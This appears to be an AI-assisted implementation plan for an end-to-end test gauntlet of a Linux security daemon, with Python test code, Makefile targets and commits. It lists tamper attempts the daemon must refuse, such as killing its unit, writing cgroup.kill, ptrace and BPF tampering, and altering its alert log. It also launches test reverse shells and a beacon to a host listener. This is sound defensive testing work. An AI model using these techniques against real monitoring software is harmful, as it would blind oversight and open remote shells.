REFUSALS: tuple[Refusal, ...] = (
    Refusal("kill -9", "command", ("/usr/bin/kill", "-9", "{pid}"), "signal", output="not permitted"),
    Refusal("systemctl kill -s KILL", "manager", ("systemctl", "kill", "-s", "KILL", UNIT), "signal"),
    Refusal("systemctl kill -s TERM", "manager", ("systemctl", "kill", "-s", "TERM", UNIT), "signal"),
    Refusal("systemctl stop the unit", "systemd", ("systemctl", "stop", UNIT), None, output="Operation refused"),
    # S5 §4.0: the slice refuses a manual stop too.
    Refusal("systemctl stop the slice", "systemd", ("systemctl", "stop", SLICE), None, output="Operation refused"),
    Refusal("cgroup.kill of its cgroup", "helper", _write("{cgroup}/cgroup.kill"), "cgroup", "open"),
    Refusal("cgroup.kill of its slice", "helper", _write("{slice}/cgroup.kill"), "cgroup", "open"),
    Refusal("cgroup.freeze of its cgroup", "helper", _write("{cgroup}/cgroup.freeze"), "cgroup", "open"),
    Refusal("cgroup.freeze of its slice", "helper", _write("{slice}/cgroup.freeze"), "cgroup", "open"),
    Refusal("memory.max of its cgroup", "helper", _write("{cgroup}/memory.max"), "cgroup", "open",
            setup="test -e {cgroup}/memory.max"),
    Refusal("memory.max of its slice", "helper", _write("{slice}/memory.max"), "cgroup", "open",
            setup="test -e {slice}/memory.max"),
    # The destination's cgroup.procs is nobody's: the move is refused at the write (S5 §1.5).
    Refusal("a move of its pid", "helper", (f"{BIN}/try_write", "write", "{dest}/cgroup.procs", "{token}", "{pid}"),
            "cgroup", "write", setup="mkdir {dest}", cleanup="rmdir {dest}"),
    Refusal("oom_score_adj", "helper", _write("/proc/{pid}/oom_score_adj"), "oom-adj", "open"),
    Refusal("ptrace attach", "helper", (f"{BIN}/ptrace_attach", "{pid}", "{token}"), "ptrace", "attach"),
    Refusal("a BPF fd by id", "maps", (f"{BIN}/bpf_tamper", "map-ids", "{token}"), "bpf-fd"),
    Refusal("BPF_OBJ_GET of a pin", "helper", (f"{BIN}/bpf_tamper", "obj-get", "{pin}", "{token}"), "bpf-fd", "obj-get"),
    Refusal("a kprobe load", "helper", (f"{BIN}/bpf_tamper", "prog-kprobe", "{token}"), "bpf-load", "prog-load"),
    Refusal("bpffs unmount", "command", ("umount", "/sys/fs/bpf"), "umount"),
    Refusal("a write to the alert log", "helper", _write("{store}"), "file", "open"),
    Refusal("a hardlink to the alert log", "command", ("ln", "{store}", "{link}"), "file", output="not permitted",
            cleanup="rm -f {link}"),
    Refusal("a write through a bind mount of the store", "helper",
            (f"{BIN}/try_write", "create", "{view}/{token}", "{token}"), "file", "open",
            setup="mkdir -p {view} && mount --bind /var/log/aios/sentinel {view}", cleanup="umount {view}; rmdir {view}"),
    Refusal("chattr +i on the alert log", "command", ("chattr", "+i", "{store}"), "file", output="not permitted"),
)


def fill(text: str, values: dict[str, str]) -> str:
    """A refusal's argv word or shell line with its placeholders filled."""
    return text.format_map(values)


def dump_commands(cursor: Cursor | None) -> list[tuple[str, str]]:
    """S5 §4.2's failure dump: the daemon's alerts (the newest 50, to keep the serial console
    short), its status, and the journal since the row's cursor."""
    cmds = [
        ("sentinel alerts --json (newest 50)", "sentinel alerts --json --limit 50"),
        ("sentinel status", "sentinel status"),
    ]
    if cursor is not None and cursor.journal:
        cmds.append((
            "journal since the row's cursor",
            f"journalctl --no-pager --after-cursor={shlex.quote(cursor.journal)} | tail -n 400",
        ))
    else:
        cmds.append(("journal of this boot (last 400 lines)", "journalctl -b --no-pager | tail -n 400"))
    return cmds


def render_dump(name: str, sections: Sequence[tuple[str, int | None, str]]) -> str:
    parts = [f"# gauntlet failure dump: {name}\n"]
    for title, rc, output in sections:
        status = "" if rc is None else f" (exit {rc})"
        parts.append(f"\n## {title}{status}\n\n{output}\n")
    return "".join(parts)


def resync(shell: Shell, timeout: float = 15.0) -> None:
    """After a failed row the shell may still be running its command: interrupt it and wait
    for a fresh numbered result (serial.py's protocol skips the stale output)."""
    shell.serial.send("\x03")
    time.sleep(0.5)
    shell.run("true", timeout)
```

- [ ] **Step 4: Run them and see them pass**

Run: `$PYTEST -p no:cacheprovider -p pytester -q tests/e2e/test_gauntlet_unit.py`
Expected: `84 passed`.

- [ ] **Step 5: Commit**

```bash
make check
git add tests/e2e/rows.py tests/e2e/test_gauntlet_unit.py
git commit -F - <<'MSG'
test(e2e): storm brake, refusal table, budget, SysRq, shutdown and beacon checks, dump (S5 §4.2-4.3)

Four automatic actions a minute at most; the refusal sweep's 22 cases with how
each is refused and which self-guard alert it raises; the budget from cgroup
CPU time and the RSS breakdown; the SysRq and shutdown probes' bounds; the
beacon by host accepts and its own cadence; a failed row's shell is interrupted
before its dump.

Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>
Claude-Session: https://claude.ai/code/session_017tTdANxhvEAWe4ixpoG1P2
MSG
```

---

## Task 16: `make e2e` runs the base suite then the gauntlet; `make e2e-gauntlet` only the gauntlet

**Files:**
- Modify: `Makefile` (`.PHONY`; `e2e`; new `e2e-gauntlet`)
- Modify: `tests/e2e/test_gauntlet_unit.py` (imports; one new test)

s4-v2 4.1: "`make e2e` runs the base suite then the gauntlet; `make e2e-gauntlet` runs only the gauntlet." Two pytest runs: a base-suite failure stops `make e2e` before the gauntlet. The image's tools are checked before the first VM starts.

- [ ] **Step 1: Write the failing test**

In `tests/e2e/test_gauntlet_unit.py`, add `from .vm import REPO` after the `test_harness_unit` import, and append:

```python
# --- Makefile ----------------------------------------------------------------------------


def make_n(target: str) -> str:
    return subprocess.run(["make", "-n", target], cwd=REPO, capture_output=True, text=True, check=True).stdout


def test_make_e2e_runs_the_base_suite_then_the_gauntlet_and_e2e_gauntlet_only_the_gauntlet() -> None:
    e2e = make_n("e2e")
    assert (
        e2e.index("-m e2e.vm")
        < e2e.index("-m e2e.assets --check-tools")
        < e2e.index("tests/e2e/test_e2e.py")
        < e2e.index("tests/e2e/test_sentinel.py")
    )

    gauntlet = make_n("e2e-gauntlet")
    assert "-m e2e.vm\n" in gauntlet and "-m e2e.assets --check-tools\n" in gauntlet
    assert "tests/e2e/test_sentinel.py" in gauntlet and "test_e2e.py" not in gauntlet
```

- [ ] **Step 2: Run it and see it fail**

Run: `$PYTEST -p no:cacheprovider -p pytester -q tests/e2e/test_gauntlet_unit.py -k make_e2e`
Expected: FAIL — `ValueError: substring not found` (`make -n e2e` has no `e2e.assets` line).

- [ ] **Step 3: Change the targets**

In `Makefile`, in the `.PHONY` list replace `iso iso-check clean-iso e2e sentinel-vmtest FORCE` with `iso iso-check clean-iso e2e e2e-gauntlet sentinel-vmtest FORCE`, and replace

```make
# Install the newest out/aios-*.iso into a VM and run spec §1 (a)-(g). No root, about an
# hour. A failed run keeps the VM disk in build/e2e/; E2E_ARGS=--keep-vm keeps it after a pass too.
E2E_ARGS ?=
e2e: tools
	cd tests && $(PYTHON) -m e2e.vm
	$(PYTEST) -p no:cacheprovider -v -rs tests/e2e/test_e2e.py $(E2E_ARGS)
```

with

```make
# Install the newest out/aios-*.iso into a VM and run spec §1 (a)-(g), then install it again
# into the Sentinel gauntlet's VM and run the gauntlet (S5 §4). No root; each suite installs
# its own system (the package mirrors must answer). A failed run keeps the VM disks in
# build/e2e/ and build/e2e/gauntlet/, and a failed gauntlet row its dump in
# build/e2e/gauntlet/dumps/; E2E_ARGS=--keep-vm keeps the disks after a pass too.
E2E_ARGS ?=
e2e: tools
	cd tests && $(PYTHON) -m e2e.vm
	cd tests && $(PYTHON) -m e2e.assets --check-tools
	$(PYTEST) -p no:cacheprovider -v -rs tests/e2e/test_e2e.py $(E2E_ARGS)
	$(PYTEST) -p no:cacheprovider -v -rs tests/e2e/test_sentinel.py $(E2E_ARGS)

# Only the gauntlet, on a fresh install of the newest ISO.
e2e-gauntlet: tools
	cd tests && $(PYTHON) -m e2e.vm
	cd tests && $(PYTHON) -m e2e.assets --check-tools
	$(PYTEST) -p no:cacheprovider -v -rs tests/e2e/test_sentinel.py $(E2E_ARGS)
```

- [ ] **Step 4: Run it and see it pass**

Run: `$PYTEST -p no:cacheprovider -p pytester -q tests/e2e/test_gauntlet_unit.py`
Expected: `85 passed`.

Run: `make -n e2e-gauntlet | tail -n 3`
Expected (with `PYTEST` resolved for this host, e.g. `build/venv/bin/pytest`):

```
cd tests && python3 -m e2e.vm
cd tests && python3 -m e2e.assets --check-tools
build/venv/bin/pytest -p no:cacheprovider -v -rs tests/e2e/test_sentinel.py
```

- [ ] **Step 5: Commit**

```bash
make check
git add Makefile tests/e2e/test_gauntlet_unit.py
git commit -F - <<'MSG'
build(e2e): make e2e runs the base suite then the gauntlet; make e2e-gauntlet alone (S5 §4.1)

The image's tools are checked before the first VM; a base failure stops make
before the gauntlet. Each suite installs its own system.

Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>
Claude-Session: https://claude.ai/code/session_017tTdANxhvEAWe4ixpoG1P2
MSG
```

---
## Task 17: The gauntlet suite — its fresh install, its row guard, the quiet start

**Files:**
- Create: `tests/e2e/test_sentinel.py`
- Modify: `tests/e2e/test_gauntlet_unit.py` (imports; new section)

s4-v2 4.1: "`tests/e2e/test_sentinel.py` has its own module fixture: a fresh unattended install from the newest ISO (the base suite's installer path), then the gauntlet rows in one boot, then the reboot rows." 4.2: global invariants after every row; the failure dump. 4.3 step 1: "Quiet start (boot id filtered): Secure Boot `enabled (user)` and lockdown `[integrity]` re-asserted; zero alerts of severity `medium`+ in this boot; a benign workload adds none. The simulated beacon starts in the background." This task writes the whole `Gauntlet` class — every step later rows share — the fixtures and the first row; the import list is the suite's final one (every name exists after Task 15). The quiet start also checks, in the VM, that the user rows' line lands in a scope of the user's own manager (binding amendment 5), and captures the invariants' baseline. The module is not incremental: rows do not depend on each other except where a docstring says so (test_213 needs the beacon test_100 started).

- [ ] **Step 1: Write the failing test**

In `tests/e2e/test_gauntlet_unit.py`, add `import ast` to the plain imports, and append:

```python
# --- test_sentinel.py --------------------------------------------------------------------


def gauntlet_tests() -> list[str]:
    """The gauntlet's tests in definition order, which is the order pytest runs them."""
    tree = ast.parse((HERE / "test_sentinel.py").read_text())
    return [n.name for n in tree.body if isinstance(n, ast.FunctionDef) and n.name.startswith("test_")]


def test_the_gauntlet_rows_run_in_numbered_sections() -> None:
    # test_<section><row>_…: the section is spec 4.3's step (1-7), and rows run in order.
    numbers = [int(re.match(r"test_(\d{3})_", name).group(1)) for name in gauntlet_tests()]

    assert numbers and numbers == sorted(numbers) and len(set(numbers)) == len(numbers)
    assert {n // 100 for n in numbers} <= set(range(1, 8))
```

- [ ] **Step 2: Run it and see it fail**

Run: `$PYTEST -p no:cacheprovider -p pytester -q tests/e2e/test_gauntlet_unit.py -k numbered_sections`
Expected: FAIL — `FileNotFoundError: … tests/e2e/test_sentinel.py`.

- [ ] **Step 3: Write the suite's frame and the quiet start**

Create `tests/e2e/test_sentinel.py`:

```python
"""The Sentinel end-to-end gauntlet (S5 §4, core spec §14): every detection, every S5a fix and
every refusal on an installed system — the shipped unit, kernel, Secure Boot and
lockdown=integrity — installed fresh from the newest ISO for this suite (build/e2e/gauntlet/).

Each row is its own test, in the order of spec §4.3. A row takes a cursor, acts, then asserts
its alert by rule id and its own pid or token (rows.Expect) and its effect (exit code and
errno, the success marker, cgroup.freeze). After every row until the SysRq row the global
invariants hold: the daemon the gauntlet started with runs on, never restarted, and nothing
reported a restart, an overflow or a lockdown. The module is not incremental: rows do not
depend on each other except where a docstring says so. A failing row leaves
build/e2e/gauntlet/dumps/<test>.txt.

Run it with `make e2e` (after the base suite) or `make e2e-gauntlet`. The console transcript
is build/e2e/gauntlet/serial.log.
"""

from __future__ import annotations

import json
import re
import shutil
import time
from dataclasses import dataclass
from pathlib import Path
from typing import Iterator

import pytest

from .assets import VOLUME, build_assets, tool_problems
from .hostnet import HostNet
from .rows import (
    ASSETS,
    BIN,
    CURSOR_CMD,
    DRIVERS,
    EROFS,
    FORBIDDEN_RULES,
    HOST_IP,
    INVARIANT_PROPS,
    REFUSALS,
    SLICE,
    UNIT,
    AlertWatch,
    Cursor,
    Expect,
    Frozen,
    HelperResult,
    Invariants,
    Refusal,
    Row,
    StormBrake,
    alert_seconds,
    assert_ran,
    assert_refused,
    beacon_problems,
    budget_problems,
    cpu_percent,
    dns_setup,
    dns_teardown,
    driver,
    dump_commands,
    fill,
    gap_in,
    helper,
    invariant_problems,
    map_refusals,
    parse_alerts,
    parse_cursor,
    parse_helper,
    parse_props,
    props_cmd,
    render_dump,
    resync,
    sh,
    shutdown_problems,
    since_beat_in,
    stop_unit_cmd,
    summarize,
    sysrq_problems,
    system_unit_cmd,
    token,
    unit_prop_cmd,
    user_cmd,
    wait_until,
)
from .serial import Result, Shell, login_root_shell
from .test_e2e import BOOT_TIMEOUT, Machine, assert_sentinel_running, install_from_iso, should_delete_vm
from .vm import E2E_INSTALL, Vm, default_config, gauntlet_config, missing_requirements

CONFIG = gauntlet_config(default_config())
MISSING = missing_requirements(CONFIG) + tool_problems()

pytestmark = pytest.mark.skipif(bool(MISSING), reason="; ".join(MISSING) or "ready")

USER = E2E_INSTALL["USERNAME"]
HOST = E2E_INSTALL["HOSTNAME"]
PASSWORD = E2E_INSTALL["USER_PASSWORD"]
HOME = f"/home/{USER}"
STATE = "/run/aios-sentinel/state"
STORE = "/var/log/aios/sentinel/alerts.jsonl"
# The fresh install boots gen-1, and no row builds another generation (binding amendment 4).
GEN = "gen-0001"
# The SysRq row's runtime drop-in (4.3 step 6): with the unit's RestartSec=1 the restart
# would close the gap before the 5 s lockdown arms.
DROPIN_DIR = "/run/systemd/system/aios-sentinel.service.d"
DROPIN = f"{DROPIN_DIR}/90-gauntlet-restart.conf"
RESTART_SEC = 20
PROBE_DIR = "/run/gauntlet-probe"
SYSRQ_PROBE = "gauntlet-sysrq-probe.service"
SHUTDOWN_DIR = "/run/gauntlet-shutdown"
SHUTDOWN_PROBE = "gauntlet-shutdown-probe.service"
# A slice the shutdown does not stop (DefaultDependencies=no, as aios_sentinel.slice).
PROBE_SLICE = "gauntletprobe.slice"
LIVE_CONFIG_DIR = "/run/gauntlet-config"


@dataclass
class Beacon:
    """The simulated beacon: started at the quiet start, checked last of the detection rows."""

    row: Row
    exe: str
    log: str
    unit: str
    pid: int
    stopped: bool = False


class Gauntlet:
    """The VM, its root shell and the host's listeners, with the steps rows share."""

    def __init__(self, vm: Vm, net: HostNet):
        self.machine = Machine(vm)
        self.net = net
        self.brake = StormBrake()
        self.watch = AlertWatch(self.alerts_after)
        self.row: Row | None = None
        self.beacon: Beacon | None = None
        # S5 §4.2's global invariants: set at the end of the quiet start; cleared by the SysRq
        # row, or once a breach was reported.
        self.invariants: Invariants | None = None

    @property
    def shell(self) -> Shell:
        assert self.machine.shell is not None, "no root shell: the VM did not boot"
        return self.machine.shell

    # --- boot ----------------------------------------------------------------------------

    def boot(self) -> None:
        """Unlock, log in, check that gen-1 runs Sentinel ok and has every tool the rows use,
        mount the assets (S5 §4.1)."""
        shell = self.machine.boot()
        assert self.machine.gen() == 1, "a fresh install boots gen-1"
        assert_sentinel_running(shell)
        # A subshell: an `exit` in the root shell itself would end the harness's session.
        shell.check(
            "(for t in python3 chattr unshare modprobe btrfs git usbguard resolvectl systemd-run ip mount;"
            " do command -v $t >/dev/null || { echo missing $t; exit 1; }; done)"
        )
        self.mount_assets()

    def mount_assets(self) -> None:
        label = f"/dev/disk/by-label/{VOLUME}"
        self.shell.check(f"udevadm wait --timeout=60 {label}", 90)
        self.shell.check(f"mkdir -p {ASSETS} && mount -o ro {label} {ASSETS}")
        self.shell.check(f"(cd {ASSETS} && sha256sum --quiet -c SHA256SUMS)", 60)

    def relogin(self) -> Shell:
        """After SysRq-i killed every shell: a CR for a fresh login prompt (the getty was
        restarted), then the boot's own login."""
        serial = self.machine.serial
        serial.sendline("")
        self.machine.shell = login_root_shell(serial, USER, PASSWORD, HOST, BOOT_TIMEOUT)
        return self.machine.shell

    # --- rows ----------------------------------------------------------------------------

    def begin(self, name: str, *, current: bool = True) -> Row:
        """A new row: its token, and its cursor taken now (S5 §4.2)."""
        row = Row(name, token(name), parse_cursor(self.shell.check(CURSOR_CMD, 60)))
        if current:
            self.row = row
        return row

    def alerts_after(self, cursor: Cursor) -> list[dict]:
        res = self.shell.run(sh(driver("alerts.py", "after", cursor.alert, cursor.ts)), 60)
        if res.rc == 3:
            raise AssertionError(f"the row's cursor {cursor.alert} is not among the alerts:\n{res.output}")
        assert res.rc == 0, f"alerts.py after exited {res.rc}:\n{res.output}"
        return parse_alerts(res.output)

    def assert_quiet(self, when: str) -> None:
        """No alert of severity medium or above in this boot (4.3 step 1; binding amendment 7)."""
        loud = parse_alerts(self.shell.check(sh(driver("alerts.py", "since-boot", "--min", "medium")), 60))
        assert not loud, f"{len(loud)} alert(s) of severity medium or above {when}:\n{summarize(loud)}"

    def user(self, argv: list[str], timeout: float = 120) -> Result:
        """argv as the test user, in a scope of the user's own manager (S5 §4.1)."""
        return self.shell.run(user_cmd(USER, argv), timeout)

    def user_check(self, argv: list[str], timeout: float = 120) -> str:
        res = self.user(argv, timeout)
        assert res.rc == 0, f"{argv} as {USER} exited {res.rc}:\n{res.output}"
        return res.output

    def run_helper(
        self, row: Row, argv: list[str], *, user: bool = True, timeout: float = 120
    ) -> tuple[Result, HelperResult]:
        """A helper as the user (or as root), its announced pids added to the row."""
        res = self.user(argv, timeout) if user else self.shell.run(sh(argv), timeout)
        parsed = parse_helper(res.output, row.token)
        row.pids.update(parsed.pids)
        return res, parsed

    def run_as_pid(self, row: Row, argv: list[str], *, user: bool = False) -> Result:
        """A stock command announced by as_pid.sh, so its alert matches by pid."""
        res, parsed = self.run_helper(row, driver("as_pid.sh", row.token, *argv), user=user)
        assert parsed.pids, f"as_pid.sh announced nothing:\n{res.output}"
        return res

    def install_marker(self, path: str) -> None:
        """The marker at `path`, owned by the user, executable."""
        self.user_check(["/usr/bin/install", "-m", "0755", f"{BIN}/marker", path])

    # --- units and the daemon --------------------------------------------------------------

    def main_pid(self, unit: str, user: str | None = None) -> int:
        return int(self.shell.check(unit_prop_cmd(unit, "MainPID", user)) or 0)

    def wait_main_pid(self, unit: str, user: str | None = None, timeout: float = 15) -> int:
        pids: list[int] = []

        def started() -> bool:
            pids.append(self.main_pid(unit, user))
            return pids[-1] > 0

        wait_until(started, timeout, f"{unit} never got a main process")
        return pids[-1]

    def daemon_props(self) -> dict[str, str]:
        return parse_props(self.shell.check(props_cmd(UNIT, *INVARIANT_PROPS, "ControlGroup")))

    def daemon_pid(self) -> int:
        """sentineld's pid, from the manager."""
        return self.main_pid(UNIT)

    def assert_daemon_unchanged(self, pid: int) -> None:
        """The same sentineld runs, active, not frozen, and reports ok."""
        props = self.daemon_props()
        assert (props["ActiveState"], props["MainPID"]) == ("active", str(pid)), props
        assert self.shell.check(f"cat {STATE}") == "ok"
        assert self.shell.check(f"cat /sys/fs/cgroup{props['ControlGroup']}/cgroup.freeze") == "0"

    def capture_invariants(self) -> Invariants:
        """The baseline of S5 §4.2's global invariants: this daemon, this cursor."""
        props = self.daemon_props()
        assert props["NRestarts"] == "0", props
        cursor = parse_cursor(self.shell.check(CURSOR_CMD, 60))
        return Invariants(props["MainPID"], props["ExecMainStartTimestampMonotonic"], cursor)

    def invariant_problems(self) -> list[str]:
        base = self.invariants
        assert base is not None
        props = self.daemon_props()
        rules = [word for rule in FORBIDDEN_RULES for word in ("--rule", rule)]
        res = self.shell.run(sh(driver("alerts.py", "after", base.cursor.alert, base.cursor.ts, *rules)), 60)
        problems = invariant_problems(base, props, parse_alerts(res.output) if res.rc == 0 else [])
        if res.rc != 0:
            problems.append(f"alerts.py after the gauntlet's first cursor exited {res.rc}:\n{res.output}")
        return problems

    def install_restart_dropin(self) -> None:
        """A runtime drop-in RestartSec=20 under /run (4.3 step 6)."""
        self.shell.check(
            f"mkdir -p {DROPIN_DIR} && printf '[Service]\\nRestartSec={RESTART_SEC}\\n' >{DROPIN}"
            " && systemctl daemon-reload"
        )
        assert self.shell.check(unit_prop_cmd(UNIT, "RestartUSec")) == f"{RESTART_SEC}s"

    # --- the beacon ------------------------------------------------------------------------

    def start_beacon(self, port: int) -> None:
        """The simulated beacon from /tmp in a scope of the user's manager, in the background
        (4.3 step 1). Its row (213) takes its cursor here, so the exec-tmp alert of its start
        falls inside it."""
        row = self.begin("213", current=False)
        exe, log = f"/tmp/{row.token}", f"/tmp/{row.token}.log"
        self.user_check(["/usr/bin/install", "-m", "0755", f"{BIN}/beacon", exe])
        self.shell.check(user_cmd(USER, [exe, HOST_IP, str(port), row.token, log], unit=row.token, wait=False))
        unit = f"{row.token}.service"
        pid = self.wait_main_pid(unit, USER)
        row.pids.add(pid)
        self.beacon = Beacon(row, exe, log, unit, pid)

    def stop_beacon(self) -> None:
        if self.beacon is None or self.beacon.stopped:
            return
        self.shell.check(stop_unit_cmd(f"{self.beacon.row.token}.scope", self.beacon.unit, user=USER))
        self.beacon.stopped = True

    # --- quarantines -----------------------------------------------------------------------

    def freeze_user_shell(self, row: Row, script: str) -> Frozen:
        """A reverse shell the user runs in a scope of their own manager (core spec §14),
        frozen by reverse-shell. The shell is a child of the scope's first process (`sh -c
        '… & wait'`), as from a terminal: a scope whose last process left for the quarantine
        dies, and a release would have nowhere to return the shell to (open question 12d)."""
        self.brake.acquire()
        line = f"{sh(driver(script, HOST_IP, str(self.net.shells.port), row.token))} & wait"
        self.shell.check(user_cmd(USER, ["/usr/bin/sh", "-c", line], unit=row.token, wait=False))
        return self._frozen(row, f"{row.token}.service", USER)

    def freeze_system_service(self, row: Row) -> Frozen:
        """The same reverse shell as a system.slice service, deliberately (S5 §4.1): frozen, and
        killed at service_freeze_timeout — two actions within the minute."""
        self.brake.acquire(2)
        self.shell.check(
            system_unit_cmd(driver("revshell_bash.sh", HOST_IP, str(self.net.shells.port), row.token), unit=row.token)
        )
        return self._frozen(row, f"{row.token}.service", None)

    def _frozen(self, row: Row, unit: str, user: str | None) -> Frozen:
        """The freeze, matched by the token in the shell's argv; the shell's pid is the
        alert's (in a user row it is not the unit's main process)."""
        alert = self.watch.wait(row, [Expect("reverse-shell", "frozen")])["reverse-shell"][0]
        pid = alert["process"]["pid"]
        row.pids.add(pid)
        q = Frozen(alert["id"], pid, unit, user, alert)
        row.marks.append(q.id)
        return q

    def assert_frozen(self, q: Frozen, *, service: bool) -> None:
        """cgroup.freeze reads 1, the shell is in the quarantine, and its record names where it
        came from: a service's process gets a deadline, a scope's none (S5 §2.3)."""
        freeze, *procs = self.shell.check(f"cat {q.cgroup}/cgroup.freeze {q.cgroup}/cgroup.procs").split()
        assert freeze == "1", f"{q.cgroup}/cgroup.freeze reads {freeze}"
        assert str(q.pid) in procs, f"pid {q.pid} is not in {q.cgroup}: {procs}"
        record = json.loads(self.shell.check(f"cat {q.record}"))
        origin = record["original"][str(q.pid)]
        if service:
            assert origin.endswith(f"/{q.unit}") and record["deadlineNs"] is not None, record
        else:
            assert origin.endswith(f"/{q.unit.removesuffix('.service')}.scope"), record
            assert record["deadlineNs"] is None, record

    def assert_released(self, q: Frozen) -> None:
        """release thawed it: the cgroup and the record are gone and the shell runs again — it
        reads its socket, destroyed at the freeze, and exits, which a frozen process could not
        do."""
        wait_until(lambda: self.shell.run(f"test -e {q.cgroup}").rc == 1, 10, f"{q.cgroup} is still there after release")
        self.shell.check(f"test ! -e {q.record}")
        self.assert_unit_ended(q)

    def assert_killed(self, q: Frozen) -> None:
        """kill emptied the cgroup."""
        empty = f'test ! -e {q.cgroup} || test -z "$(cat {q.cgroup}/cgroup.procs)"'
        wait_until(lambda: self.shell.run(empty).rc == 0, 10, f"{q.cgroup} still holds processes after kill")
        self.assert_unit_ended(q)

    def assert_unit_ended(self, q: Frozen) -> None:
        wait_until(
            lambda: self.shell.run(unit_prop_cmd(q.unit, "ActiveState", q.user)).output in ("inactive", "failed"),
            20,
            f"{q.unit} still runs",
        )
        wait_until(lambda: self.shell.run(f"test -e /proc/{q.pid}").rc == 1, 10, f"pid {q.pid} still exists")

    def await_expiry(self, row: Row, q: Frozen, timeout: float) -> float:
        """Wait for quarantine-expired; return the seconds from the freeze to the kill by the
        two alerts' timestamps (the daemon's clock, not the console's)."""
        hits = self.watch.wait(row, [Expect("quarantine-expired", "killed", event={"quarantine": q.id})], timeout=timeout)
        return alert_seconds(hits["quarantine-expired"][0]) - alert_seconds(q.alert)

    # --- failure dump ----------------------------------------------------------------------

    def recover_and_dump(self, name: str) -> Path:
        """S5 §4.2's failure dump, after interrupting whatever the failed row left running."""
        path = CONFIG.workdir / "dumps" / f"{name}.txt"
        path.parent.mkdir(parents=True, exist_ok=True)
        sections: list[tuple[str, int | None, str]] = []
        try:
            resync(self.shell)
            for title, cmd in dump_commands(self.row.cursor if self.row else None):
                res = self.shell.run(cmd, 120)
                sections.append((title, res.rc, res.output))
        except AssertionError as err:  # SerialTimeout and SerialClosed are AssertionErrors
            sections.append(("the dump stopped", None, str(err)))
        path.write_text(render_dump(name, sections))
        return path


@pytest.fixture(scope="module")
def net() -> Iterator[HostNet]:
    hostnet = HostNet()
    try:
        yield hostnet
    finally:
        hostnet.close()


@pytest.fixture(scope="module")
def g(request: pytest.FixtureRequest, net: HostNet) -> Iterator[Gauntlet]:
    """A fresh install of the newest ISO in build/e2e/gauntlet/, booted and logged in, the
    assets attached to every boot from the disk (S5 §4.1, binding amendment 3). Teardown
    deletes the disk and the TPM state only when every row passed and no phase failed, and
    never with --keep-vm."""
    iso = build_assets(CONFIG.workdir / "assets")
    vm = Vm(CONFIG, assets=iso)
    try:
        vm.prepare(E2E_INSTALL)
        vm.start(install=True)
        gauntlet = Gauntlet(vm, net)
        install_from_iso(gauntlet.machine)
        gauntlet.boot()
        yield gauntlet
    finally:
        vm.stop()
    module = request.node
    total = sum(1 for item in request.session.items if item.parent is module)
    passed = getattr(module, "_aios_passed", 0)
    failed = getattr(module, "_aios_any_failed", False)
    if not failed and should_delete_vm(request.config.getoption("--keep-vm"), passed, total):
        CONFIG.disk.unlink(missing_ok=True)
        shutil.rmtree(CONFIG.tpm_dir, ignore_errors=True)


@pytest.fixture(autouse=True)
def row_guard(request: pytest.FixtureRequest, g: Gauntlet) -> Iterator[None]:
    """After every row: its failure dump when it failed (S5 §4.2), then the global invariants
    until the SysRq row (binding amendment 10)."""
    yield
    report = getattr(request.node, "rep_call", None)
    if report is not None and report.failed:
        print(f"failure dump: {g.recover_and_dump(request.node.name)}")
    if g.invariants is not None:
        problems = g.invariant_problems()
        if problems:
            g.invariants = None  # reported once: later rows are not blamed for it
            pytest.fail(f"global invariants broken after {request.node.name}:\n" + "\n".join(problems))


# --- 1. Quiet start ------------------------------------------------------------------------


def test_100_a_fresh_install_starts_quiet_and_the_beacon_starts(g: Gauntlet, net: HostNet) -> None:
    """(4.3 step 1) The fresh install's first boot: Secure Boot is on with the installer's keys
    and the kernel is locked down to integrity; no alert of severity medium or above in this
    boot (binding amendment 7), and a benign workload — git clone of the manifest repository,
    journalctl, usbguard list-rules — adds none. The user rows' line lands in a scope of the
    user's own manager (binding amendment 5). The global invariants start here, then the
    simulated beacon starts from /tmp in the background; test_213 checks it last."""
    shell = g.shell
    state = shell.run("systemctl is-system-running --wait", 300)
    assert state.output == "running", shell.run("systemctl --failed --no-legend").output
    assert "enabled (user)" in shell.check("bootctl status 2>/dev/null | grep -i 'secure boot'")
    assert "[integrity]" in shell.check("cat /sys/kernel/security/lockdown")
    g.row = None
    g.assert_quiet("in this boot")

    out = g.user_check(["/usr/bin/sh", "-c", "id -u; cat /proc/self/cgroup"]).splitlines()
    assert out[0] == "1000", out
    assert re.fullmatch(r"0::/user\.slice/user-1000\.slice/user@1000\.service/app\.slice/[^/]+\.scope", out[-1]), out

    clone = f"/root/{token('100')}"
    shell.check(f"git clone -q /persist/aios/config {clone} && rm -rf {clone}", 180)
    shell.check("journalctl -b --no-pager -n 500 >/dev/null && usbguard list-rules >/dev/null")
    time.sleep(5)
    g.assert_quiet("after the benign workload")

    g.invariants = g.capture_invariants()
    g.start_beacon(net.beacon.port)
    assert shell.run(f"test -e /proc/{g.beacon.pid}").rc == 0, "the beacon exited at once"
```

- [ ] **Step 4: Collect the suite**

Run: `$PYTEST -p no:cacheprovider --collect-only -q tests/e2e/test_sentinel.py`
Expected: `tests/e2e/test_sentinel.py::test_100_a_fresh_install_starts_quiet_and_the_beacon_starts` and `1 test collected` (the module imports; at run time it is skipped when the ISO or a tool is missing, with the reason).

- [ ] **Step 5: Run the unit tests**

Run: `$PYTEST -p no:cacheprovider -p pytester -q tests/e2e/test_gauntlet_unit.py`
Expected: `86 passed`.

- [ ] **Step 6: Commit**

```bash
make check
git add tests/e2e/test_sentinel.py tests/e2e/test_gauntlet_unit.py
git commit -F - <<'MSG'
test(e2e): the gauntlet suite, its fresh install, row guard and quiet start (S5 §4.1-4.3)

Its own module fixture installs the newest ISO in build/e2e/gauntlet/ with the
base suite's install path and mounts the assets. No medium+ alert in this boot,
none after a benign workload; user rows land in a scope of the user's manager.
After every row the global invariants are checked and a failed row is dumped.
The simulated beacon starts from /tmp.

Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>
Claude-Session: https://claude.ai/code/session_017tTdANxhvEAWe4ixpoG1P2
MSG
```

---

## Task 18: Detection rows — memfd, `/dev/shm`, `/tmp`, `/var/tmp` and deleted-file execs; reverse shells

**Files:**
- Modify: `tests/e2e/test_sentinel.py` (append section 2's first rows)
- Modify: `tests/e2e/test_gauntlet_unit.py` (`GAUNTLET_ROWS` and its test)

